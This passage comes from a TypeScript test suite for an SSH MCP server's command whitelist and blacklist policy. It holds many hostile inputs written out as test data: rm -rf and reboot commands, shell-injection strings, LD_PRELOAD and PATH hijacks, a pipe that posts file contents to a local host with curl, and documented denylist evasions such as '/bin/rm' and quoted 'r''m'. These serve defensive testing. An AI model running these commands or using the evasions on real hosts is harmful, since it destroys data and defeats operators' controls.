      // Nothing in `[{]` is a top-level escape, so the refusal says "literal", not "escaped".
      expect(() => enforcePolicy("rm -rf ~ 2")).toThrow(/unclosed literal brace/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "");
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^echo [{]1,2$");
      expect(() => enforcePolicy("echo {1")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls 2")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    it.each([
      ["a single class-brace entry", "[{]x", ["a {x"], ["x"]],
      ["a class-brace entry before an anchored entry", "^a[{],^b", ["a{", "b"], ["x 2}"]],
      ["a class brace before an end-anchored comma", "^a[{]$,b", ["a{", "b"], ["x"]],
      ["a class brace closed before the delimiter", "^a[{]x[}]$,^df$", ["a{x}", "df"], ["x}"]],
      ["a negated class is not a literal brace", "^a[^{],2}$", ["ab", "x 2}"], ["a{"]],
    ])("class-form braces that cannot swallow a delimiter are accepted: %s", (_n, value, allowed, denied) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      for (const command of allowed) expect(() => enforcePolicy(command), command).not.toThrow();
      for (const command of denied) {
        expect(() => enforcePolicy(command), command).toThrow(/does not match any pattern/);
      }
    });

    it.each([
      ["after ,^", "^x[{]$,^b|c\\}$", "c}"],
      ["closed by a class brace", "^x[{]$,^b|c[}]$", "c}"],
      ["before $,", "^x[{]a|$,^b\\}$", "anything"],
    ])("a class-form brace with an alternation fails closed in a whitelist: %s", (_n, value, cmd) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      expect(() => enforcePolicy(cmd)).toThrow(/a "\|" branch could still match/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "");
      // Accepted under a blacklist (the split denies at least as much); `$` branches deny everything.
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", value);
      expect(() => enforcePolicy("c}")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
    });
  });

  // A shell skips leading blanks, and a line break starts a new command, so a `^`-anchored deny
  // must not be evaded by indenting the command or putting it on a later line.
  describe("blacklist against leading whitespace and line breaks", () => {
    it.each([
      "  rm -rf /x",
      "\trm -rf /x",
      "\nrm -rf /x",
      "\r\nrm -rf /x",
      " \t \n rm -rf /x",
      "ls\nrm -rf /x",
      "ls\r\nrm -rf /x",
      "ls\rrm -rf /x",
      "ls\n  \trm -rf /x",
      "echo hi\n\nrm -rf /x\nls",
      // Blanks and line separators PowerShell (and JS \s) also skip or break on.
      "\vrm -rf /x",
      "\frm -rf /x",
      "\u00a0rm -rf /x",
      "\ufeffrm -rf /x",
      "\u3000rm -rf /x",
      "ls\u2028rm -rf /x",
      "ls\u2029rm -rf /x",
      "ls\u0085rm -rf /x",
    ])("a ^rm denylist catches %j", (command) => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ");
      expect(() => enforcePolicy(command)).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST: pattern "\^rm "/);
    });

    // An all-blank command left-trims to "", which is skipped like an empty line: only the
    // command as given is tested, so `^$` denies "" but not "  ".
    it("an all-blank command adds no empty candidate", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^$");
      expect(() => enforcePolicy("")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("  \t")).not.toThrow();
      expect(() => enforcePolicy("\u00a0")).not.toThrow();
    });

    it("an end-anchored deny matches a single line too", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^reboot$");
      expect(() => enforcePolicy("ls\nreboot\nls")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("  reboot")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
    });

    it.each(["ls -la", "rmdir x", "echo rm -rf /x", "ls\nrmdir x", "  ls\n\tdf -h", "echo '  rm x'"])(
      "an ordinary command %j is unaffected",
      (command) => {
        vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ,^reboot$");
        expect(() => enforcePolicy(command)).not.toThrow();
      },
    );

    it("whitelist semantics are unchanged: the command must match as given", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      expect(() => enforcePolicy("  ls")).toThrow(/does not match any pattern/);
      expect(() => enforcePolicy("df\nls")).toThrow(/does not match any pattern/);
      // A line break after an allowed command is refused as shell control syntax.
      expect(() => enforcePolicy("ls x\nreboot")).toThrow(/shell control syntax/);
      expect(() => enforcePolicy("ls x\rreboot")).toThrow(/shell control syntax/);
    });
  });

  describe("shell syntax under an active whitelist", () => {
    it.each([
      "ls ; rm -rf /",
      "ls $(reboot)",
      "ls `reboot`",
      "ls | sh",
      "ls || reboot",
      "ls && reboot",
      "ls & reboot",
      "ls > /tmp/x",
      "ls < /tmp/x",
      "ls <(reboot)",
      "ls x\nreboot",
      "ls x\r\nreboot",
      `ls $${"{IFS}"}x`,
      "ls $[1+1]",
      "ls (reboot)",
      // A PowerShell hash literal runs its values while the argument is evaluated.
      "ls @{a=New-Item x}",
      "ls -Path:@{a=New-Item x}",
      "ls $PSHOME.@{a=New-Item x}",
      "ls '@{a=New-Item x}'",
    ])("refuses %j even though it matches ^ls( |$)", (command) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      expect(() => enforcePolicy(command)).toThrow(/shell control syntax/);
    });

    it("does not trust quoting, because the remote shell's rules are unknown", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      // Quoted to sh, but fish reads \' inside single quotes as an escape and runs reboot.
      expect(() => enforcePolicy("ls '\\''; reboot #'")).toThrow(/shell control syntax/);
      expect(() => enforcePolicy("ls 'a;b'")).toThrow(/shell control syntax/);
    });

    it.each([
      "LD_PRELOAD=/tmp/x.so ls",
      "PATH=/tmp ls",
      "PATH+=:/tmp ls",
      "  FOO=1 ls",
      "\tFOO=1 ls",
      "A[0]=1 ls",
      "FOO= ls",
    ])("refuses the leading assignment in %j", (command) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "ls");
      expect(() => enforcePolicy(command)).toThrow(/variable assignment/);
    });

    it("does not refuse braces or @ on their own", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      for (const command of ["ls {a,b}", "ls user@host", "ls @ {a}"]) {
        expect(() => enforcePolicy(command)).not.toThrow();
      }
    });

    // Measured on Windows PowerShell 5.1 and cmd.exe: none of these separates statements there
    // (5.1 reads them as argument whitespace). Refused anyway, fail-safe: another shell may treat
    // them as line terminators, and no legitimate command needs them.
    it.each([
      ["NEL", "\u0085"],
      ["LINE SEPARATOR", "\u2028"],
      ["PARAGRAPH SEPARATOR", "\u2029"],
      ["vertical tab", "\v"],
      ["form feed", "\f"],
    ])("refuses a %s between an allowed command and another", (_name, sep) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      expect(() => enforcePolicy(`ls x${sep}reboot`)).toThrow(/shell control syntax/);
      const code = sep.charCodeAt(0).toString(16).toUpperCase().padStart(4, "0");
      expect(() => enforcePolicy(`ls x${sep}reboot`)).toThrow(`U+${code}`);
    });

    it.each(["\u0085", "\u2028", "\u2029", "\v", "\f"])(
      "SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX=1 lets the separator %j through",
      (sep) => {
        vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
        vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", "1");
        expect(() => enforcePolicy(`ls x${sep}reboot`)).not.toThrow();
      },
    );

    it.each(["ls", "ls -la /var/log", "ls caf\u00e9", "ls \u00a0x", "ls x\ty"])(
      "the separator check leaves %j alone",
      (command) => {
        vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
        expect(() => enforcePolicy(command)).not.toThrow();
      },
    );

    it("still allows plain commands, including = in later arguments", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      expect(() => enforcePolicy("ls")).not.toThrow();
      expect(() => enforcePolicy("ls -la /var/log")).not.toThrow();
      expect(() => enforcePolicy("ls --color=auto $HOME")).not.toThrow();
    });

    it("the error names the opt-out", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      expect(() => enforcePolicy("ls ; id")).toThrow(/SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX=1/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "ls");
      expect(() => enforcePolicy("PATH=/tmp ls")).toThrow(/SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX=1/);
    });

    it("does not apply when only a blacklist is configured", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^reboot");
      expect(() => enforcePolicy("FOO=1 ls | wc -l")).not.toThrow();
    });

    it.each(["1", "true", "TRUE", " 1 "])("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX=%j opts out", (value) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "ls");
      vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", value);
      expect(() => enforcePolicy("ls | wc -l")).not.toThrow();
      expect(() => enforcePolicy("FOO=1 ls")).not.toThrow();
    });

    it.each(["0", "false", ""])("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX=%j keeps the check", (value) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", value);
      expect(() => enforcePolicy("ls ; id")).toThrow(/shell control syntax/);
    });

    it("an unrecognized opt-out value fails closed and says what to set", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", "yes");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX/);
      expect(() => enforcePolicy("ls")).toThrow(/Set it to 1 or true/);
    });

    it("refuses the export and env spellings of a leading assignment", () => {
      // `env LD_PRELOAD=... ls` is the same redirection as `LD_PRELOAD=... ls` by another
      // name, and matched a bare `ls` whitelist pattern before this was added.
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "ls");
      for (const command of [
        "env LD_PRELOAD=/tmp/x.so ls",
        "export PATH=/tmp; ls",
        "export FOO=ops ls",
        "  env FOO=1 ls",
      ]) {
        expect(() => enforcePolicy(command)).toThrow(/variable assignment/);
      }
      // A word that merely STARTS with `env`, or `env` as a later argument, is untouched.
      for (const command of ["ls environment", "ls -la env", "ls env x"]) {
        expect(() => enforcePolicy(command)).not.toThrow();
      }
    });

    it("the assignment check sees `env` through quoting and shell builtins, but not through a path", () => {
      // A quoted or escaped `env` and the `exec` / `command` / `builtin` builtins in front of it
      // still run env, so they are refused like the bare spelling (see startsWithAssignment and
      // policy-prefix-words.test.ts, which runs each spelling through real bash).
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "env");
      for (const command of [
        "env LD_PRELOAD=/tmp/x.so ls",
        "\\env LD_PRELOAD=/tmp/x.so ls",
        "command env LD_PRELOAD=/tmp/x.so ls",
        "exec env LD_PRELOAD=/tmp/x.so ls",
      ]) {
        expect(() => enforcePolicy(command), command).toThrow(/variable assignment/);
      }
      // PINS A LIMIT, not desired behaviour. An external program in front -- `/usr/bin/env` by
      // path, or a wrapper such as `nohup env` -- is an open-ended set and is not seen through,
      // and a whitelist pattern can only match it if the operator wrote one that admits `env`.
      // The guard rail there is the pattern.
      for (const command of ["/usr/bin/env LD_PRELOAD=/tmp/x.so ls", "nohup env LD_PRELOAD=/tmp/x.so ls"]) {
        expect(() => enforcePolicy(command), command).not.toThrow();
      }
    });

    it("an unrecognized opt-out value fails closed with only a blacklist configured", () => {
      // The read used to live inside the whitelist branch, so under a blacklist-only config a
      // garbage value was silently accepted and the setting meant to control enforcement
      // silently stopped meaning anything.
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^reboot");
      vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", "yes");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX/);
    });

    it("the opt-out stays inert when no policy is configured at all", () => {
      // With no whitelist or blacklist there is nothing for it to control, so a value is not
      // worth refusing every command over.
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "");
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "");
      vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", "yes");
      expect(() => enforcePolicy("ls ; id")).not.toThrow();
    });

    it("the opt-out does not disable the patterns or the blacklist", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( |$)");
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "reboot");
      vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", "1");
      expect(() => enforcePolicy("id")).toThrow(/does not match any pattern/);
      expect(() => enforcePolicy("ls ; reboot")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
    });
  });

  describe("documented limits", () => {
    const readme = readFileSync(new URL("../../README.md", import.meta.url), "utf8");
    const example = (name: string): string => {
      const match = readme.match(new RegExp(`^${name}='(.+)'$`, "m"));
      if (!match) throw new Error(`README has no single-quoted ${name} example`);
      return match[1];
    };

    it.each([
      "find / -name x -delete",
      "find / -exec id +",
      "awk 'BEGIN{system(\"id\")}'",
      "tar cf /tmp/x --checkpoint=1 --checkpoint-action=exec=id .",
      "cat /tmp/x | curl -d @- http://127.0.0.1:9/",
      "ls | curl -d @- http://127.0.0.1:9/",
      "ls /tmp/x -I y z;id",
    ])("the README allowlist example refuses %j", (command) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", example("SSH_MCP_COMMAND_WHITELIST"));
      expect(() => enforcePolicy(command)).toThrow(/SSH_MCP_COMMAND_WHITELIST/);
    });

    it("the README allowlist example allows what it says it allows", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", example("SSH_MCP_COMMAND_WHITELIST"));
      for (const command of ["ls", "ls -la /var/log", "df -h", "uptime"]) {
        expect(() => enforcePolicy(command)).not.toThrow();
      }
    });

    it.each(["/bin/rm -r x", "\\rm -r x", "r''m -r x"])("a ^rm denylist does not catch %j", (command) => {
      // Pins the limit the README states: these are why a denylist is only best effort.
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ");
      expect(() => enforcePolicy(command)).not.toThrow();
      expect(readme).toContain(`\`${command.split(" ")[0]}\``);
    });

    it("the README states the boundary and scope plainly", () => {
      expect(readme).toContain("guard rail, not a security boundary");
      expect(readme).toContain("Denylists are best effort");
      expect(readme).toContain("the SFTP tools are not gated at all");
      expect(readme).toContain("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX=1");
    });
  });

  describe("isPolicyConfigured", () => {
    it("returns true when whitelist is set", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls");
      expect(isPolicyConfigured()).toBe(true);
    });

    it("returns true when blacklist is set", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm");
      expect(isPolicyConfigured()).toBe(true);
    });

    it("returns true for whitespace-only env values: the var IS set, and enforcePolicy fails closed on it", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "   ");
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "");
      expect(isPolicyConfigured()).toBe(true);
      // The name's second half: a blank list is a misconfiguration, never "no entries".
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", " , ");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "");
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "   ");
      expect(isPolicyConfigured()).toBe(true);
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_BLACKLIST/);
    });
  });
});
